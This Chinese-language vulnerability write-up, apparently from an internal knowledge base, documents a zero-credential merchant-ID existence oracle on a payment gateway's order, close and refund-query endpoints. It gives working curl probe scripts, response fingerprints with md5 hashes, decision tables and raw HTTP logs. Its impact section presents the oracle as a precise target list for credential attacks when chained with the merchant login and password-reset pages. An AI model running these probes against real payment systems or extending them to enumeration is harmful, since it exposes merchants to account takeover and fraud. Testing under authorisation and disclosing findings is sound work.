# 秋风支付 V2 下单族 /api/pay/{create,close,refundquery} 零签名商户 ID 存在性 oracle

## 一句话结论
V2 机器商户 API 的**下单 / 关单 / 退款查询**族，在完全不提供 `sign`、`sign_type` 的情况下先查商户表，形成可判读的二值 oracle：

| 观测（HTTP 200，Content-Type: application/json; charset=utf-8） | 含义 |
|---|---|
| **38B** / md5 `b21445149a4d6b12a312c9488a555dde` / `{"code":-1,"msg":"商户不存在！"}` | pid 不在商户表（查库层直接拒） |
| **38B** / md5 `4a6eadbe7de6987fe47e7e3a0eb6f4e1` / `{"code":-3,"msg":"缺少签名参数"}` | **pid 在商户表**；未带 sign 被缺签门拦下 |
| **41B** / md5 `7cdd4b7ff2a781be851eb7c0947677fa` / `{"code":-3,"msg":"RSA签名校验失败"}` | pid 在商户表；带假 sign 后进入验签层 |

关键：**前两态同为 38B**，只看长度会误判 —— 必须比 md5 或 msg。

## 与同 host 已有 oracle 的差异（别串用判据）
| 入口族 | 真实 pid | 不存在 pid | 是否需要先凑 sign | 已有条目 |
|---|---|---|---|---|
| V1 `/api.php`（GET act=query 等） | 38B「商户密钥错误」 | 37B「商户ID不存在」 | 需要 key 参数（值任意） | kb#28193 |
| V1 `/mapi.php`（POST） | 38B「缺少签名参数」 | 38B「商户不存在！」 | 只要 pid | kb#28193 |
| V1 `/submit.php`（POST，HTML） | 1824B「缺少签名参数」 | 1827B「商户[x]不存在！」 | 不吃 sign | kb#28193 |
| V2 `/api/transfer/{balance,query,submit}` | 41B「RSA/MD5签名校验失败」 | 38B「商户不存在！」 | **必须**带 sign + sign_type，否则短路成「缺少签名参数」 | kb#28286 |
| V2 `/api/pay/submit`（HTML） | 1842B「你还未配置支付接口商户！」 | 1832B「商户[x]不存在！」 | 不需要 | kb#28286 |
| **本族 `/api/pay/{create,close,refundquery}`** | 38B「缺少签名参数」 | 38B「商户不存在！」 | **不需要**（close/refundquery 已实测无 sign 即分叉） | 本条目 |

两条要点：
1. **本族的门序更靠前**：close / refundquery 在**完全不带 sign** 时，`pid=999999` 已回「商户不存在！」、`pid=1001` 回「缺少签名参数」→ 商户查库发生在缺签门之前。照 kb#28286 的「必须带假 sign」经验照做，虽仍能命中，但会把「缺少签名参数」误读成 oracle 不成立。
2. 本族两态 md5 与 kb#28193 里 V1 `/mapi.php` 的两态 md5 **逐字相同**（b2144514… / 4a6eadbe…）→ 同一套文案模板。跨族比对时别把「md5 一样」当成「同一端点」。

## 前置条件
- 公网可达的秋风支付 PHP 网关（本实例 `/api/transfer/*`、`/api/pay/submit` 同 host，Tencent EdgeOne 前置，响应头带 `EO-LOG-UUID` / `EO-Cache-Status`）。
- 零账号 / 零 Cookie / 零 Authorization / 零站点断言 / 零商户密钥。
- `curl -sk --noproxy '*'` **直连**；桌面 Chrome UA；串行间隔 ≥2s（本批实测未触发 429，Retry-After 全空）。
- 只做点值抽样（几个手写 pid），**不做 pid 区间枚举**、不做字典式凭据强度验证。

## 步骤 1：三发定三态（主判据）
```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk -m 25 -A "$UA" -H 'Content-Type: application/x-www-form-urlencoded')
TS=$(date +%s)

for d in "pid=999999&timestamp=$TS" \
         "pid=1001&timestamp=$TS" \
         "pid=1002&timestamp=$TS&sign=x&sign_type=RSA"; do
  curl "${C[@]}" -X POST "$H/api/pay/create" --data-binary "$d" -o b.txt \
    -w "%{http_code} %{size_download}B md5="
  md5sum b.txt | cut -d' ' -f1; cat b.txt; echo
  sleep 2
done
```
本实例实测（2026-11-12，`--noproxy '*'` 直连）：
```
pid=999999                  → 200 / 38B / b21445149a4d6b12a312c9488a555dde / {"code":-1,"msg":"商户不存在！"}
pid=1                       → 200 / 38B / b21445149a4d6b12a312c9488a555dde / {"code":-1,"msg":"商户不存在！"}   ← 同 md5
pid=1001（不带 sign）        → 200 / 38B / 4a6eadbe7de6987fe47e7e3a0eb6f4e1 / {"code":-3,"msg":"缺少签名参数"}
pid=1002（sign=x, RSA）      → 200 / 41B / 7cdd4b7ff2a781be851eb7c0947677fa / {"code":-3,"msg":"RSA签名校验失败"}
```
判定：38B + `4a6eadbe…` = **pid 存在**；38B + `b2144514…` = **pid 不存在**；41B + `7cdd4b7f…` = 存在且已进验签层。

## 步骤 2：同门复现 close / refundquery
```bash
for p in close refundquery; do
  for pid in 999999 1001; do
    curl "${C[@]}" -X POST "$H/api/pay/$p" \
      --data-binary "pid=$pid&trade_no=20160806151343349&timestamp=$TS" \
      -o c_${p}_$pid.txt -w "$p pid=$pid %{http_code} %{size_download}B md5="
    md5sum c_${p}_$pid.txt | cut -d' ' -f1
    cat c_${p}_$pid.txt; echo; sleep 2
  done
done
```
实测两态：`pid=999999` → 38B `b2144514…`「商户不存在！」；`pid=1001` → 38B `4a6eadbe…`「缺少签名参数」。
→ 三个端点共用同一前置门，一个判据覆盖**下单 / 关单 / 退款查询**三条业务线。

## 判据速查
| 观测 | 结论 |
|---|---|
| 200 / 38B / md5 `b2144514…` / 「商户不存在！」 | pid 不存在，oracle 成立 |
| 200 / 38B / md5 `4a6eadbe…` / 「缺少签名参数」 | **pid 存在**（不是失败，是最便宜的阳性态） |
| 200 / 41B / md5 `7cdd4b7f…` / 「RSA签名校验失败」 | pid 存在，已过查库进验签 |
| 三个端点两态 md5 一致 | 证明共用同一段查库代码，探一个得三个 |
| 返回 trade_no / money / status / qrcode / payurl | **立即停手**：说明越过了 oracle 边界 |
| 所有 pid 完全同形 | oracle 不成立，或边缘层统一改写 |

## 常见失败原因
1. **走平台 mitm / HTTP 代理**：该域 TLS EOF 或响应体被改写 → 全阴性假结论。必须 `--noproxy '*'`（python 用 `trust_env=False` / `ProxyHandler({})`）。
2. **只比长度**：两态都是 38B，必须比 md5 或 msg。
3. **把 `code:-3` 当失败**：`-3` 同时用于「缺少签名参数」（=存在）和「签名校验失败」两档，得结合 msg + 字节长度判。
4. **照搬 /api/transfer/* 的「必须先带 sign」经验**：本族不需要；反过来，若你把「缺少签名参数」当成 oracle 不成立，就会漏掉本族。
5. **打错 host**：`/api/pay/*`、`/api/transfer/*` 在支付网关域，商户后台在 `/user/*`。
6. **用非纯数字 pid 下结论**：本族未做参数类型宽容度标定，别把 `pid=abc` 之类的回包当阴性证据。
7. **把「商户不存在」当鉴权绕过**：它只说明查库结果，业务未执行、无数据读取、资金未动。

## 证伪条件
① 对必然存在的 pid（同套模板文档示例号段 1000/1001）也回「商户不存在！」→ 分叉不成立；
② 不同 pid 的响应在长度 + md5 上完全一致 → 无 oracle；
③ 所有 pid（含已知真号）一律回「缺少签名参数」→ 缺签门前置于查库，本族 oracle 不成立；
④ 全部响应被 EdgeOne 拦成同一拦截页 → 边缘层统一改写，结论作废。

## 影响与边界
- **影响**：零凭据、零密钥判定任意 pid 是否为本平台真实商户，且**关单/退款查询连假 sign 都不需要**。可与商户端登录/找回密码面串联，为授权内弱凭据验证提供精确打击面；本族是下单/退款链路本身，pid 标定即资金下发链路的入口筛选。
- **未取得**：任何商户密钥、余额、结算记录、转账记录、订单列表；15 发 POST 全形态均未回吐 `trade_no` / `money` / `status` / `qrcode` / `payurl`；未发起支付/退款/转账/提现；未建真实业务单。
- 本批流量边界：总量 20 发（5 GET 取接口契约 + 15 POST 标定），零凭据，未投任何收款账号/金额/回调地址/商户资料。
- 严重度 **low**（信息暴露级，不构成验签绕过）。归类 info-leak；根因属 auth-validate control（商户查库与缺签门均未后置于验签）。

## 原始请求 / 回包留档
```http
POST /api/pay/create HTTP/1.1
Host: <pay-host>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0
Content-Type: application/x-www-form-urlencoded

pid=999999&timestamp=<实时10位>&sign=x&sign_type=RSA

HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{"code":-1,"msg":"商户不存在！"}          ← 38B / md5 b21445149a4d6b12a312c9488a555dde
```
```http
POST /api/pay/create HTTP/1.1
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=1001&timestamp=<实时10位>

HTTP/1.1 200 OK

{"code":-3,"msg":"缺少签名参数"}          ← 38B / md5 4a6eadbe7de6987fe47e7e3a0eb6f4e1
```
```http
POST /api/pay/create HTTP/1.1
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=1002&timestamp=<实时10位>&sign=x&sign_type=RSA

HTTP/1.1 200 OK

{"code":-3,"msg":"RSA签名校验失败"}       ← 41B / md5 7cdd4b7ff2a781be851eb7c0947677fa
```
```http
POST /api/pay/close HTTP/1.1
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=999999&trade_no=20160806151343349&timestamp=<实时10位>&sign=x&sign_type=RSA

HTTP/1.1 200 OK

{"code":-1,"msg":"商户不存在！"}          ← 38B / b2144514…（refundquery 同）
```